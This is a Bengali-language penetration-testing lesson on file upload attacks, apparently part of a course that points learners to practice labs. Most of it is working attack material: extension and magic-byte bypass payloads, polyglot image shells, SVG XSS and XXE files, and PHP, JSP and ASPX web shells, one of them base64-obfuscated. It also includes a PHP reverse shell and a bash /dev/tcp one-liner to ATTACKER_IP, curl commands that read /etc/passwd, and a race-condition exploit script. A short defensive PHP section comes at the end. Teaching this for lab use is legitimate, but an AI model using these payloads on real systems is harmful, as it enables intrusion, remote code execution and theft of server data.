# ক্লাস ১২: File Upload Attacks — Extension Bypass, Polyglot, Web Shell RCE 📂

> **লেভেল:** Intermediate | **সময়:** ৪ ঘণ্টা | **পূর্বশর্ত:** Burp Suite (ক্লাস ০৩), Web basics

---

## 🎯 এই ক্লাসে যা শিখব

- File upload vulnerability এবং কেন এটি critical
- Client-side bypass
- Extension blacklist bypass (double ext, null byte, case)
- MIME / Content-Type spoofing
- Magic bytes bypass
- Image polyglot — ছবির ভিতরে PHP shell!
- SVG → XSS / XXE
- .htaccess upload attack
- Web shell types (PHP, JSP, ASPX)
- Race condition in upload
- Secure implementation (defense)

---

## 🧠 Concepts

```
Attack Flow:
1. File upload endpoint খুঁজে পাও
2. Validation bypass করো
3. Malicious file upload (web shell)
4. Uploaded file-এ HTTP access করো
5. Commands execute করো  →  RCE!

Validation Types:
- Client-side JS          → easiest bypass (Burp intercept)
- Content-Type / MIME     → header spoof
- Extension blacklist     → double ext, case, null byte
- Extension whitelist     → polyglot technique
- Magic bytes check       → prepend valid header
- Server-side AV scan     → obfuscation / race condition
```

---

## 🔓 Bypass Techniques

```bash
# ══════════════════════════════════════
# 1. CLIENT-SIDE BYPASS (trivial)
# ══════════════════════════════════════
# JS validates extension in browser
# → Burp Suite দিয়ে intercept করো
# → shell.php upload করো — forward করার সময় কিছু পরিবর্তন করতে হবে না

# বা: browser devtools → F12 → Console → JS disabled
# বা: "accept" attribute change করো in HTML

# ══════════════════════════════════════
# 2. CONTENT-TYPE (MIME) BYPASS
# ══════════════════════════════════════
# Normal: Content-Type: application/x-php → rejected
# Bypass: Content-Type: image/jpeg → accepted!

# Burp Repeater-এ POST body:
# ---BOUNDARY
# Content-Disposition: form-data; name="file"; filename="shell.php"
# Content-Type: image/jpeg         ← এটি change করো
#
# <?php system($_GET['cmd']); ?>
# ---BOUNDARY--

# ══════════════════════════════════════
# 3. EXTENSION BLACKLIST BYPASS
# ══════════════════════════════════════
# সার্ভার .php block করে → এইগুলো try করো:
shell.php3
shell.php4
shell.php5
shell.phtml
shell.pHp          # case variation (Windows IIS!)
shell.PHP
shell.php.jpg      # double extension (parse order matters)
shell.php%00.jpg   # null byte (PHP < 5.3.4)
shell.php.         # trailing dot (Windows)
shell.php::$DATA   # Windows NTFS alternate data stream
shell.shtml        # SSI injection on some Apache configs

# ══════════════════════════════════════
# 4. EXTENSION WHITELIST BYPASS — Polyglot
# ══════════════════════════════════════
# শুধু .jpg, .png, .gif allowed
# Strategy: ছবির ভেতরে PHP code embed করো

# Method 1: exiftool EXIF comment
exiftool -Comment='<?php system($_GET["c"]); ?>' legit.jpg
cp legit.jpg shell.jpg
# Upload as shell.jpg → if LFI exists → include file → RCE!

# Method 2: GIF magic + PHP
cat > shell.gif << 'EOF'
GIF89a;
<?php system($_GET['cmd']); ?>
EOF
# Starts with GIF89a → magic byte check passes!
# Has .gif extension → whitelist passes!

# Method 3: PNG header prepend
python3 - << 'PY'
png_sig = b'\x89PNG\r\n\x1a\n'
php_code = b'<?php system($_GET["cmd"]); ?>'
open('shell.php.png','wb').write(png_sig + php_code)
print("Created shell.php.png")
PY

# ══════════════════════════════════════
# 5. MAGIC BYTES BYPASS
# ══════════════════════════════════════
# JPEG magic: FF D8 FF
# PNG  magic: 89 50 4E 47
# GIF  magic: 47 49 46 38

python3 - << 'PY'
jpeg_magic = b'\xff\xd8\xff\xe0'
php_pay    = b'<?php system($_GET["cmd"]); ?>'
open('magic_shell.php','wb').write(jpeg_magic + php_pay)
print("shell with JPEG magic bytes created")
PY

# ══════════════════════════════════════
# 6. SVG → XSS or XXE
# ══════════════════════════════════════
# Site allows SVG? → XSS via script tag:
cat > xss.svg << 'XML'
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.cookie)</script>
</svg>
XML

# SVG → XXE (read server files):
cat > xxe.svg << 'XML'
<?xml version="1.0"?>
<!DOCTYPE svg [
  <!ENTITY f SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&f;</text>
</svg>
XML
```

---

## 🐚 Web Shell Payloads

```php
<?php system($_GET['cmd']); ?>                    // simplest
<?php echo shell_exec($_REQUEST['c']); ?>         // reliable
<?php passthru($_GET['cmd']); ?>                  // stream output
<?php echo `$_GET[c]`; ?>                         // backtick exec

// Formatted output:
<?php echo "<pre>".shell_exec($_GET['c'])."</pre>"; ?>

// Obfuscated (base64):
<?php eval(base64_decode('c3lzdGVtKCRfR0VUWydjJ10pOw==')); ?>
// decodes → system($_GET['c']);

// Reverse shell (edit IP and port):
<?php
$sock=fsockopen("ATTACKER_IP",4444);
$proc=proc_open('/bin/sh',array(0=>$sock,1=>$sock,2=>$sock),$pipes);
?>
// Attacker: nc -lvnp 4444
```

```jsp
<%-- JSP for Apache Tomcat / Java --%>
<%@page import="java.io.*"%>
<%
String c=request.getParameter("cmd");
Process p=Runtime.getRuntime().exec(c);
InputStream i=p.getInputStream();
byte[] b=new byte[i.available()];
i.read(b);
out.write(new String(b));
%>
```

```aspx
<%-- ASPX for IIS / .NET --%>
<%@ Page Language="C#" %>
<%
System.Diagnostics.ProcessStartInfo p=new System.Diagnostics.ProcessStartInfo();
p.FileName="cmd.exe";
p.Arguments="/c "+Request["c"];
p.RedirectStandardOutput=true;
p.UseShellExecute=false;
Response.Write(System.Diagnostics.Process.Start(p).StandardOutput.ReadToEnd());
%>
```

---

## 📍 Finding & Triggering Uploaded Files

```bash
# ══════════════════════════════════════
# COMMON UPLOAD PATHS
# ══════════════════════════════════════
/uploads/         /upload/          /files/
/media/           /assets/uploads/  /static/uploads/
/images/          /img/             /content/uploads/
/wp-content/uploads/               /userfiles/
/data/uploads/

# brute force path:
ffuf -u https://target.com/FUZZ/shell.php -w /usr/share/wordlists/dirb/common.txt
gobuster dir -u https://target.com/uploads/ -w /usr/share/wordlists/dirb/common.txt

# ══════════════════════════════════════
# EXECUTE COMMANDS
# ══════════════════════════════════════
curl "https://target.com/uploads/shell.php?cmd=id"
curl "https://target.com/uploads/shell.php?cmd=whoami"
curl "https://target.com/uploads/shell.php?c=cat+/etc/passwd"

# Reverse shell from web shell:
# Attacker: nc -lvnp 4444
curl "https://target.com/uploads/shell.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/ATTACKER_IP/4444+0>%261'"
```

---

## ⚡ .htaccess Upload Attack (Apache)

```bash
# If you can upload .htaccess → control execution in that directory!

# Trick 1: Make .jpg execute as PHP
cat > .htaccess << 'EOF'
AddType application/x-httpd-php .jpg
EOF
# upload .htaccess → then upload shell.jpg → access shell.jpg → PHP runs!

# Trick 2: Make custom extension run as PHP
cat > .htaccess << 'EOF'
AddHandler application/x-httpd-php .x99
EOF
# upload shell.x99 → triggers PHP!

# Trick 3: Enable PHP in uploads dir
cat > .htaccess << 'EOF'
php_flag engine on
EOF
```

---

## ⚡ Race Condition in Upload

```python
# Server flow: accept → scan/validate → delete if bad
# Gap between accept and delete → execute during window!

import threading, requests

UPLOAD_URL = "https://target.com/upload"
EXEC_URL   = "https://target.com/uploads/shell.php"

def upload():
    while True:
        with open("shell.php","rb") as f:
            requests.post(UPLOAD_URL, files={"file":("shell.php", f)})

def execute():
    while True:
        r = requests.get(EXEC_URL + "?cmd=id")
        if "uid=" in r.text:
            print("[RCE!]", r.text.strip())
            import sys; sys.exit()

t = threading.Thread(target=upload, daemon=True)
t.start()
execute()
```

---

## 🛡️ Defense (Secure Implementation)

```php
// 1. Whitelist extensions only (never blacklist!):
$allowed = ['jpg','jpeg','png','gif','pdf'];
$ext = strtolower(pathinfo($_FILES['f']['name'], PATHINFO_EXTENSION));
if (!in_array($ext, $allowed)) die("Not allowed");

// 2. Validate true MIME (not Content-Type header!):
$finfo = new finfo(FILEINFO_MIME_TYPE);
$mime = $finfo->file($_FILES['f']['tmp_name']);
$ok_mimes = ['image/jpeg','image/png','image/gif','application/pdf'];
if (!in_array($mime, $ok_mimes)) die("Invalid type");

// 3. Random rename → no guessing path:
$name = bin2hex(random_bytes(16)) . '.' . $ext;
move_uploaded_file($_FILES['f']['tmp_name'], '/safe/storage/'.$name);

// 4. Store OUTSIDE webroot → not directly accessible!
// Serve via: readfile('/var/storage/'.$name);

// 5. Disable PHP execution in uploads/ (via .htaccess):
// php_flag engine off
// RemoveHandler .php .php3 .php5 .phtml
```

---

## ✅ চেকলিস্ট

- [ ] Content-Type spoof করে PHP shell upload করেছি
- [ ] Double extension (shell.php.jpg) trial করেছি
- [ ] GIF polyglot বানিয়ে upload করেছি
- [ ] Web shell দিয়ে `id` ও `whoami` চালিয়েছি
- [ ] Web shell থেকে reverse shell নিয়েছি (netcat)
- [ ] .htaccess upload by Apache-এ PHP enable করেছি
- [ ] Race condition script লিখে test করেছি
- [ ] PortSwigger File Upload Labs সব complete করেছি
